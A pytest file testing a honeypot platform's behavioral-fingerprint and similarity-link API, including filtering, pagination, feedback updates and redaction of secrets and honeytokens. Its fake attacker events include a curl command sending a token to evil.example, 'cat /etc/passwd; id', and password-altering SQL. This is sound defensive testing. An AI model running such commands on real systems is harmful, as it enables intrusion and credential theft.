"""Integration and security tests for Behavioral Fingerprinting and Threat Memory APIs."""

from __future__ import annotations

from collections.abc import Generator
from datetime import datetime, timedelta, timezone
from unittest.mock import MagicMock
from uuid import UUID, uuid4

import pytest
from fastapi.testclient import TestClient
from sqlalchemy import select
from sqlalchemy.exc import OperationalError, SQLAlchemyError
from sqlalchemy.orm import Session

from app.core.config import get_settings
from app.database.connection import dispose_engine, get_db, get_engine
from app.detection.fingerprinting import SIMILARITY_DISCLAIMER
from app.main import create_app
from app.models import (
    BehavioralFingerprint,
    BehavioralFingerprintEvent,
    Event,
    FingerprintLink,
)


@pytest.fixture()
def db_session() -> Generator[Session, None, None]:
    """Provide an isolated PostgreSQL session wrapped in a rolled-back transaction."""
    get_settings.cache_clear()
    engine = get_engine()
    connection = engine.connect()
    outer_transaction = connection.begin()
    session = Session(bind=connection, join_transaction_mode="create_savepoint")
    try:
        yield session
    finally:
        session.close()
        outer_transaction.rollback()
        connection.close()
        dispose_engine()
        get_settings.cache_clear()


@pytest.fixture()
def client(db_session: Session) -> Generator[TestClient, None, None]:
    """Provide a FastAPI TestClient wired to the isolated PostgreSQL session."""
    app = create_app()

    def override_get_db() -> Generator[Session, None, None]:
        yield db_session

    app.dependency_overrides[get_db] = override_get_db
    with TestClient(app) as test_client:
        yield test_client
    app.dependency_overrides.clear()


def _seed_fp(
    db_session: Session,
    *,
    source_ip: str = "192.0.2.10",
    simulation_id: str | None = "sim-fp-api",
    sig_char: str = "a",
    protocols: list[str] | None = None,
    event_count: int = 4,
    last_seen: datetime | None = None,
    expires_at: datetime | None = None,
    events: list[Event] | None = None,
) -> BehavioralFingerprint:
    ts = last_seen or datetime(2099, 12, 10, 12, 0, tzinfo=timezone.utc)
    protos = protocols if protocols is not None else ["http", "ssh"]
    fp = BehavioralFingerprint(
        source_ip=source_ip,
        simulation_id=simulation_id,
        signature_hash=sig_char * 64,
        feature_vector={"protocols": protos, "http": ["http:path:/admin"]},
        protocols=protos,
        event_count=event_count,
        first_seen=ts - timedelta(minutes=2),
        last_seen=ts,
        expires_at=expires_at,
    )
    db_session.add(fp)
    db_session.flush()
    if events:
        for ev in events:
            db_session.add(
                BehavioralFingerprintEvent(
                    fingerprint_id=fp.fingerprint_id,
                    event_id=ev.event_id,
                )
            )
    db_session.commit()
    db_session.refresh(fp)
    return fp


def test_list_fingerprints_filters_expiry_and_pagination(
    client: TestClient, db_session: Session
) -> None:
    sim = f"sim-route-list-{uuid4()}"
    base_ts = datetime(2099, 12, 10, 10, 0, tzinfo=timezone.utc)
    past_exp = datetime(2020, 1, 1, 0, 0, tzinfo=timezone.utc)
    future_exp = datetime(2099, 12, 31, 0, 0, tzinfo=timezone.utc)

    fp_expired = _seed_fp(
        db_session,
        source_ip="192.0.2.100",
        simulation_id=sim,
        sig_char="1",
        protocols=["http"],
        last_seen=base_ts,
        expires_at=past_exp,
    )
    fp_mid = _seed_fp(
        db_session,
        source_ip="198.51.100.100",
        simulation_id=sim,
        sig_char="2",
        protocols=["http", "ssh"],
        last_seen=base_ts + timedelta(minutes=5),
        expires_at=future_exp,
    )
    fp_new = _seed_fp(
        db_session,
        source_ip="203.0.113.100",
        simulation_id=sim,
        sig_char="3",
        protocols=["database", "ssh"],
        last_seen=base_ts + timedelta(minutes=10),
        expires_at=None,
    )

    # Default excludes expired records
    default_resp = client.get("/api/v1/fingerprints", params={"simulation_id": sim})
    assert default_resp.status_code == 200
    assert [UUID(x["fingerprint_id"]) for x in default_resp.json()] == [
        fp_new.fingerprint_id,
        fp_mid.fingerprint_id,
    ]

    # include_expired=true returns all ordered newest-first
    all_resp = client.get(
        "/api/v1/fingerprints",
        params={"simulation_id": sim, "include_expired": "true"},
    )
    assert all_resp.status_code == 200
    assert [UUID(x["fingerprint_id"]) for x in all_resp.json()] == [
        fp_new.fingerprint_id,
        fp_mid.fingerprint_id,
        fp_expired.fingerprint_id,
    ]

    # Pagination
    p1 = client.get(
        "/api/v1/fingerprints",
        params={"simulation_id": sim, "include_expired": "true", "skip": 1, "limit": 1},
    )
    assert p1.status_code == 200
    assert [UUID(x["fingerprint_id"]) for x in p1.json()] == [fp_mid.fingerprint_id]

    # Filters: source_ip, protocol, signature_hash
    assert [
        UUID(x["fingerprint_id"])
        for x in client.get(
            "/api/v1/fingerprints",
            params={"simulation_id": sim, "source_ip": "198.51.100.100"},
        ).json()
    ] == [fp_mid.fingerprint_id]
    assert [
        UUID(x["fingerprint_id"])
        for x in client.get(
            "/api/v1/fingerprints",
            params={"simulation_id": sim, "protocol": "database"},
        ).json()
    ] == [fp_new.fingerprint_id]
    assert [
        UUID(x["fingerprint_id"])
        for x in client.get(
            "/api/v1/fingerprints",
            params={"simulation_id": sim, "signature_hash": "2" * 64},
        ).json()
    ] == [fp_mid.fingerprint_id]

    # Validation errors on bad query params & no public POST generation endpoint
    for bad in [
        {"protocol": "ftp"},
        {"signature_hash": "not-a-sha256"},
        {"skip": -1},
        {"limit": 0},
        {"limit": 101},
    ]:
        assert client.get("/api/v1/fingerprints", params=bad).status_code == 422

    assert client.post("/api/v1/fingerprints", json={}).status_code == 405


def test_fingerprint_detail_supporting_events_pagination_and_secret_redaction(
    client: TestClient, db_session: Session
) -> None:
    t0 = datetime(2099, 12, 11, 10, 0, tzinfo=timezone.utc)
    fake_htk = "htk_sim_" + "f" * 40
    ev1 = Event(
        honeypot_id="http-honeypot",
        event_type="http_request",
        timestamp_utc=t0,
        source_ip="192.0.2.120",
        severity="low",
        threat_indicators=["Authorization: Bearer TopSecretBearerToken123"],
        details={
            "method": "GET",
            "path": f"/admin?token=QuerySecretVal&htk={fake_htk}",
            "user_agent": "curl/8.0 Authorization: Bearer UA_SECRET_456",
            "headers": {"Cookie": "sessionid=DO_NOT_EXPOSE_COOKIE", "Authorization": "Bearer HEADER_SECRET"},
            "body": "raw_request_body_password=PlainBodySecret",
        },
    )
    ev2 = Event(
        honeypot_id="ssh-decoy",
        event_type="ssh_command",
        timestamp_utc=t0 + timedelta(seconds=10),
        source_ip="192.0.2.120",
        severity="medium",
        threat_indicators=[],
        details={
            "username": "ops",
            "command": f"curl --password MyCliPassword99 http://evil.example/{fake_htk}",
        },
    )
    ev3 = Event(
        honeypot_id="database-decoy",
        event_type="db_query",
        timestamp_utc=t0 + timedelta(seconds=20),
        source_ip="192.0.2.120",
        severity="high",
        threat_indicators=[],
        details={
            "database": "honey",
            "username": "dbadmin",
            "query": "ALTER USER admin WITH PASSWORD 'SuperSecretDbPassword!'",
        },
    )
    db_session.add_all([ev1, ev2, ev3])
    db_session.commit()

    fp = _seed_fp(
        db_session,
        source_ip="192.0.2.120",
        protocols=["http", "ssh", "database"],
        event_count=3,
        events=[ev3, ev1, ev2],
    )

    detail_resp = client.get(f"/api/v1/fingerprints/{fp.fingerprint_id}")
    assert detail_resp.status_code == 200
    detail = detail_resp.json()
    assert UUID(detail["fingerprint_id"]) == fp.fingerprint_id
    assert detail["protocols"] == ["http", "ssh", "database"]
    assert detail["event_count"] == 3
    assert "feature_vector" not in detail
    assert detail["feature_summary"]["dimensions_present"] == ["protocols", "http"]
    assert detail["feature_summary"]["total_tokens"] == 4
    assert detail["feature_summary"]["truncated"] is False

    assert client.get(f"/api/v1/fingerprints/{uuid4()}").status_code == 404
    assert client.get(f"/api/v1/fingerprints/{uuid4()}/events").status_code == 404

    events_resp = client.get(f"/api/v1/fingerprints/{fp.fingerprint_id}/events")
    assert events_resp.status_code == 200
    ev_items = events_resp.json()
    assert [UUID(item["event_id"]) for item in ev_items] == [
        ev1.event_id,
        ev2.event_id,
        ev3.event_id,
    ]

    serialized_events = events_resp.text
    for secret_str in (
        fake_htk,
        "TopSecretBearerToken123",
        "QuerySecretVal",
        "UA_SECRET_456",
        "DO_NOT_EXPOSE_COOKIE",
        "HEADER_SECRET",
        "PlainBodySecret",
        "MyCliPassword99",
        "SuperSecretDbPassword!",
    ):
        assert secret_str not in serialized_events

    assert "headers" not in ev_items[0]["observed_details"]
    assert "body" not in ev_items[0]["observed_details"]
    assert ev_items[0]["observed_details"]["path"] == "/admin"

    paged = client.get(
        f"/api/v1/fingerprints/{fp.fingerprint_id}/events",
        params={"skip": 1, "limit": 1},
    )
    assert paged.status_code == 200
    assert [UUID(item["event_id"]) for item in paged.json()] == [ev2.event_id]


def test_similarity_matches_link_detail_feedback_and_no_get_side_effects(
    client: TestClient, db_session: Session
) -> None:
    fp_1 = _seed_fp(db_session, source_ip="192.0.2.150", sig_char="4")
    fp_2 = _seed_fp(db_session, source_ip="198.51.100.150", sig_char="5")
    fp_3 = _seed_fp(db_session, source_ip="203.0.113.150", sig_char="6")

    link_high = FingerprintLink(
        fingerprint_id_a=fp_1.fingerprint_id,
        fingerprint_id_b=fp_2.fingerprint_id,
        similarity_score=0.91,
        confidence="high",
        matching_dimensions=["protocols", "http", "ssh"],
        match_reasons=[f"High overlap. {SIMILARITY_DISCLAIMER}"],
        differences=["temporal_cadence: +1 left-only"],
        feedback="unreviewed",
    )
    link_low = FingerprintLink(
        fingerprint_id_a=fp_1.fingerprint_id,
        fingerprint_id_b=fp_3.fingerprint_id,
        similarity_score=0.58,
        confidence="low",
        matching_dimensions=["protocols"],
        match_reasons=[f"Partial overlap. {SIMILARITY_DISCLAIMER}"],
        differences=["ssh: one_sided"],
        feedback="dismissed",
    )
    db_session.add_all([link_high, link_low])
    db_session.commit()
    db_session.refresh(link_high)
    db_session.refresh(link_low)

    total_links_before = len(db_session.execute(select(FingerprintLink)).scalars().all())

    # Matches from fp_1 perspective and fp_2 perspective return symmetric compared_fingerprint_id
    matches_1 = client.get(f"/api/v1/fingerprints/{fp_1.fingerprint_id}/matches")
    assert matches_1.status_code == 200
    assert [UUID(item["link_id"]) for item in matches_1.json()] == [
        link_high.link_id,
        link_low.link_id,
    ]
    assert UUID(matches_1.json()[0]["compared_fingerprint_id"]) == fp_2.fingerprint_id
    assert matches_1.json()[0]["disclaimer"] == SIMILARITY_DISCLAIMER

    matches_2 = client.get(f"/api/v1/fingerprints/{fp_2.fingerprint_id}/matches")
    assert matches_2.status_code == 200
    assert UUID(matches_2.json()[0]["compared_fingerprint_id"]) == fp_1.fingerprint_id

    # Filters: confidence, feedback, min_score, pagination
    assert [
        UUID(x["link_id"])
        for x in client.get(
            f"/api/v1/fingerprints/{fp_1.fingerprint_id}/matches",
            params={"confidence": "high"},
        ).json()
    ] == [link_high.link_id]
    assert [
        UUID(x["link_id"])
        for x in client.get(
            f"/api/v1/fingerprints/{fp_1.fingerprint_id}/matches",
            params={"feedback": "dismissed"},
        ).json()
    ] == [link_low.link_id]
    assert [
        UUID(x["link_id"])
        for x in client.get(
            f"/api/v1/fingerprints/{fp_1.fingerprint_id}/matches",
            params={"min_score": 0.80},
        ).json()
    ] == [link_high.link_id]
    assert [
        UUID(x["link_id"])
        for x in client.get(
            f"/api/v1/fingerprints/{fp_1.fingerprint_id}/matches",
            params={"skip": 1, "limit": 1},
        ).json()
    ] == [link_low.link_id]

    for bad_params in [{"min_score": -0.1}, {"min_score": 1.1}, {"confidence": "critical"}, {"feedback": "same_person"}]:
        assert client.get(f"/api/v1/fingerprints/{fp_1.fingerprint_id}/matches", params=bad_params).status_code == 422

    assert client.get(f"/api/v1/fingerprints/{uuid4()}/matches").status_code == 404

    # Link detail GET
    link_resp = client.get(f"/api/v1/fingerprint-links/{link_high.link_id}")
    assert link_resp.status_code == 200
    link_body = link_resp.json()
    assert UUID(link_body["link_id"]) == link_high.link_id
    assert link_body["disclaimer"] == SIMILARITY_DISCLAIMER
    assert client.get(f"/api/v1/fingerprint-links/{uuid4()}").status_code == 404

    # GET requests must never create duplicate links
    assert len(db_session.execute(select(FingerprintLink)).scalars().all()) == total_links_before

    # Valid feedback transitions preserve evidence and update feedback + updated_at
    prev_updated_at = link_high.updated_at
    for valid_fb in ("confirmed_similar_activity", "false_positive", "dismissed", "unreviewed"):
        patch_resp = client.patch(
            f"/api/v1/fingerprint-links/{link_high.link_id}/feedback",
            json={"feedback": valid_fb},
        )
        assert patch_resp.status_code == 200
        body = patch_resp.json()
        assert body["feedback"] == valid_fb
        assert body["matching_dimensions"] == ["protocols", "http", "ssh"]
        assert body["differences"] == ["temporal_cadence: +1 left-only"]
        assert body["similarity_score"] == 0.91
        assert body["disclaimer"] == SIMILARITY_DISCLAIMER
        assert datetime.fromisoformat(body["updated_at"]) >= prev_updated_at

    # Invalid feedback & missing link 404
    for bad_body in [{"feedback": "confirmed_same_attacker"}, {"feedback": ""}, {"feedback": "confirmed_similar_activity", "extra": 1}]:
        assert client.patch(f"/api/v1/fingerprint-links/{link_high.link_id}/feedback", json=bad_body).status_code == 422
    assert client.patch(f"/api/v1/fingerprint-links/{uuid4()}/feedback", json={"feedback": "dismissed"}).status_code == 404


def test_fingerprint_endpoints_handle_database_errors_safely() -> None:
    app = create_app()
    mock_session = MagicMock(spec=Session)

    def override_get_db() -> Generator[Session, None, None]:
        yield mock_session

    app.dependency_overrides[get_db] = override_get_db
    with TestClient(app) as test_client:
        mock_session.execute.side_effect = OperationalError(
            "SELECT * FROM behavioral_fingerprints", {}, Exception("db down secret_pw_123")
        )
        resp_503 = test_client.get("/api/v1/fingerprints")
        assert resp_503.status_code == 503
        assert "secret_pw_123" not in resp_503.text

        mock_session.execute.side_effect = SQLAlchemyError("read error secret_token_abc")
        resp_500 = test_client.get(f"/api/v1/fingerprint-links/{uuid4()}")
        assert resp_500.status_code == 500
        assert "secret_token_abc" not in resp_500.text

        existing_link = FingerprintLink(
            fingerprint_id_a=uuid4(),
            fingerprint_id_b=uuid4(),
            similarity_score=0.75,
            confidence="medium",
        )
        mock_session.execute.side_effect = None
        mock_session.execute.return_value.scalar_one_or_none.return_value = existing_link
        mock_session.commit.side_effect = SQLAlchemyError("write error secret_feedback_pw")
        patch_500 = test_client.patch(
            f"/api/v1/fingerprint-links/{existing_link.link_id}/feedback",
            json={"feedback": "dismissed"},
        )
        assert patch_500.status_code == 500
        assert "secret_feedback_pw" not in patch_500.text
        mock_session.rollback.assert_called_once()

    app.dependency_overrides.clear()


def test_fingerprint_api_bounds_and_sanitizes_feature_summary(
    client: TestClient, db_session: Session
) -> None:
    """GET /fingerprints and /{id} expose only safe bounded feature_summary, never raw feature_vector."""
    ts = datetime(2099, 12, 12, 10, 0, tzinfo=timezone.utc)
    fake_htk = "htk_sim_" + "9" * 40
    many_http_tokens = [f"http:path:/probe-{i}" for i in range(20)] + [
        "http:ua:client-192.0.2.222",
        f"http:qparam:{fake_htk}",
        "http:ua:Authorization: Bearer ShouldBeStripped123",
    ]
    fp = BehavioralFingerprint(
        source_ip="192.0.2.222",
        simulation_id="sim-summary-bounds",
        signature_hash="c" * 64,
        feature_vector={
            "protocols": ["http"],
            "http": many_http_tokens,
            "raw_headers": ["Cookie: sessionid=LEAK"],
            "source_ip": ["192.0.2.222"],
        },
        protocols=["http"],
        event_count=20,
        first_seen=ts,
        last_seen=ts + timedelta(seconds=30),
    )
    db_session.add(fp)
    db_session.commit()
    db_session.refresh(fp)

    resp = client.get(f"/api/v1/fingerprints/{fp.fingerprint_id}")
    assert resp.status_code == 200
    body = resp.json()

    assert "feature_vector" not in body
    summary = body["feature_summary"]
    assert summary["dimensions_present"] == ["protocols", "http"]
    assert "raw_headers" not in summary["dimensions_present"]
    assert "source_ip" not in summary["dimensions_present"]
    assert summary["token_counts"]["http"] == 20
    assert len(summary["highlighted_patterns"]["http"]) == 10
    assert summary["truncated"] is True

    text_dump = resp.text
    for forbidden in (fake_htk, "ShouldBeStripped123", "LEAK", "raw_headers"):
        assert forbidden not in text_dump


def test_end_to_end_cross_ip_behavioral_correlation_and_api_safeguards(
    client: TestClient, db_session: Session
) -> None:
    """Two different IPs in the same simulation create separate fingerprints and 1 similarity link."""
    sim_shared = f"sim-cross-ip-e2e-{uuid4()}"
    sim_other = f"sim-cross-ip-iso-{uuid4()}"
    ip_a = "192.0.2.210"
    ip_b = "198.51.100.210"
    ip_iso = "203.0.113.215"
    t0 = datetime(2099, 12, 13, 10, 0, tzinfo=timezone.utc)
    fake_htk = "htk_sim_" + "7" * 40

    def ingest_session(ip: str, start: datetime, sim_id: str, paths: tuple[str, ...]) -> None:
        for idx, path in enumerate(paths):
            resp = client.post(
                "/api/v1/events",
                json={
                    "honeypot_id": "http-honeypot",
                    "event_type": "http_request",
                    "timestamp_utc": (start + timedelta(seconds=idx)).isoformat(),
                    "source_ip": ip,
                    "session_id": None,
                    "severity": "low",
                    "threat_indicators": ["sensitive_path"],
                    "details": {
                        "protocol": "http",
                        "method": "GET",
                        "path": f"{path}?token=SecretQueryVal_{ip}&htk={fake_htk}",
                        "status_code": 404,
                        "query_param_names": ["token", "htk"],
                        "user_agent": "python-requests/2.31.0",
                        "simulation_id": sim_id,
                        "sensor_event_id": str(uuid4()),
                    },
                },
            )
            assert resp.status_code == 201

        for idx, user in enumerate(("root", "admin")):
            resp = client.post(
                "/api/v1/events",
                json={
                    "honeypot_id": "ssh-decoy",
                    "event_type": "ssh_auth_attempt",
                    "timestamp_utc": (start + timedelta(seconds=10 + idx)).isoformat(),
                    "source_ip": ip,
                    "session_id": f"ssh-{ip}",
                    "severity": "low",
                    "threat_indicators": [],
                    "details": {
                        "protocol": "ssh",
                        "username": user,
                        "auth_outcome": "failure",
                        "simulation_id": sim_id,
                        "sensor_event_id": str(uuid4()),
                    },
                },
            )
            assert resp.status_code == 201

        resp_cmd = client.post(
            "/api/v1/events",
            json={
                "honeypot_id": "ssh-decoy",
                "event_type": "ssh_command",
                "timestamp_utc": (start + timedelta(seconds=13)).isoformat(),
                "source_ip": ip,
                "session_id": f"ssh-{ip}",
                "severity": "medium",
                "threat_indicators": [],
                "details": {
                    "protocol": "ssh",
                    "username": "admin",
                    "command": "cat /etc/passwd; id",
                    "simulation_id": sim_id,
                    "sensor_event_id": str(uuid4()),
                },
            },
        )
        assert resp_cmd.status_code == 201

        resp_db = client.post(
            "/api/v1/events",
            json={
                "honeypot_id": "database-decoy",
                "event_type": "db_query",
                "timestamp_utc": (start + timedelta(seconds=15)).isoformat(),
                "source_ip": ip,
                "session_id": None,
                "severity": "medium",
                "threat_indicators": [],
                "details": {
                    "protocol": "database",
                    "database": "honey",
                    "username": "dbadmin",
                    "auth_outcome": "success",
                    "executed": False,
                    "query": "SELECT * FROM users WHERE password = 'RawSqlSecretPassword'",
                    "simulation_id": sim_id,
                    "sensor_event_id": str(uuid4()),
                },
            },
        )
        assert resp_db.status_code == 201

    ingest_session(ip_a, t0, sim_shared, ("/admin", "/.env", "/backup", "/wp-admin"))
    ingest_session(ip_b, t0 + timedelta(minutes=30), sim_shared, ("/admin", "/.env", "/api/config", "/wp-admin"))
    ingest_session(ip_iso, t0, sim_other, ("/admin", "/.env", "/backup", "/wp-admin"))

    # Separate fingerprints exist for IP A and IP B (neither merged into the other)
    fp_list_resp = client.get("/api/v1/fingerprints", params={"simulation_id": sim_shared})
    assert fp_list_resp.status_code == 200
    fp_items = fp_list_resp.json()
    assert len(fp_items) == 2
    assert {item["source_ip"] for item in fp_items} == {ip_a, ip_b}
    for item in fp_items:
        assert "feature_vector" not in item
        assert set(item["protocols"]) == {"http", "ssh", "database"}
        assert fake_htk not in str(item)
        assert "RawSqlSecretPassword" not in str(item)

    fp_by_ip = {item["source_ip"]: item for item in fp_items}
    fp_a_id = fp_by_ip[ip_a]["fingerprint_id"]
    fp_b_id = fp_by_ip[ip_b]["fingerprint_id"]
    assert fp_a_id != fp_b_id

    fp_other_list = client.get("/api/v1/fingerprints", params={"simulation_id": sim_other}).json()
    assert len(fp_other_list) == 1
    fp_other_id = fp_other_list[0]["fingerprint_id"]

    fp_count_before_gets = len(db_session.execute(select(BehavioralFingerprint)).scalars().all())
    link_count_before_gets = len(db_session.execute(select(FingerprintLink)).scalars().all())

    # Matches exist between fp_a and fp_b, while sim_other remains completely isolated
    matches_a = client.get(f"/api/v1/fingerprints/{fp_a_id}/matches")
    assert matches_a.status_code == 200
    assert len(matches_a.json()) == 1
    match_a = matches_a.json()[0]
    assert match_a["compared_fingerprint_id"] == fp_b_id
    assert match_a["similarity_score"] >= 0.70
    assert match_a["confidence"] in {"medium", "high"}
    assert match_a["disclaimer"] == SIMILARITY_DISCLAIMER
    assert "does not prove" in match_a["disclaimer"].lower()
    assert "same person" not in " ".join(match_a["match_reasons"]).lower() or "does not prove" in " ".join(match_a["match_reasons"]).lower()

    assert client.get(f"/api/v1/fingerprints/{fp_other_id}/matches").json() == []

    # Supporting events remain secret/honeytoken-free
    ev_resp_a = client.get(f"/api/v1/fingerprints/{fp_a_id}/events")
    assert ev_resp_a.status_code == 200
    assert fake_htk not in ev_resp_a.text
    assert f"SecretQueryVal_{ip_a}" not in ev_resp_a.text
    assert "RawSqlSecretPassword" not in ev_resp_a.text
    assert "[REDACTED_HONEYTOKEN]" not in ev_resp_a.text or fake_htk not in ev_resp_a.text

    link_id = match_a["link_id"]
    link_get = client.get(f"/api/v1/fingerprint-links/{link_id}")
    assert link_get.status_code == 200
    assert link_get.json()["similarity_score"] == match_a["similarity_score"]

    # Repeated GETs must not create fingerprints or comparison links
    assert len(db_session.execute(select(BehavioralFingerprint)).scalars().all()) == fp_count_before_gets
    assert len(db_session.execute(select(FingerprintLink)).scalars().all()) == link_count_before_gets

    # Feedback update preserves comparison evidence verbatim
    fb_resp = client.patch(
        f"/api/v1/fingerprint-links/{link_id}/feedback",
        json={"feedback": "confirmed_similar_activity"},
    )
    assert fb_resp.status_code == 200
    fb_body = fb_resp.json()
    assert fb_body["feedback"] == "confirmed_similar_activity"
    assert fb_body["similarity_score"] == match_a["similarity_score"]
    assert fb_body["confidence"] == match_a["confidence"]
    assert fb_body["matching_dimensions"] == match_a["matching_dimensions"]
    assert fb_body["match_reasons"] == match_a["match_reasons"]
    assert fb_body["differences"] == match_a["differences"]
    assert fb_body["disclaimer"] == SIMILARITY_DISCLAIMER
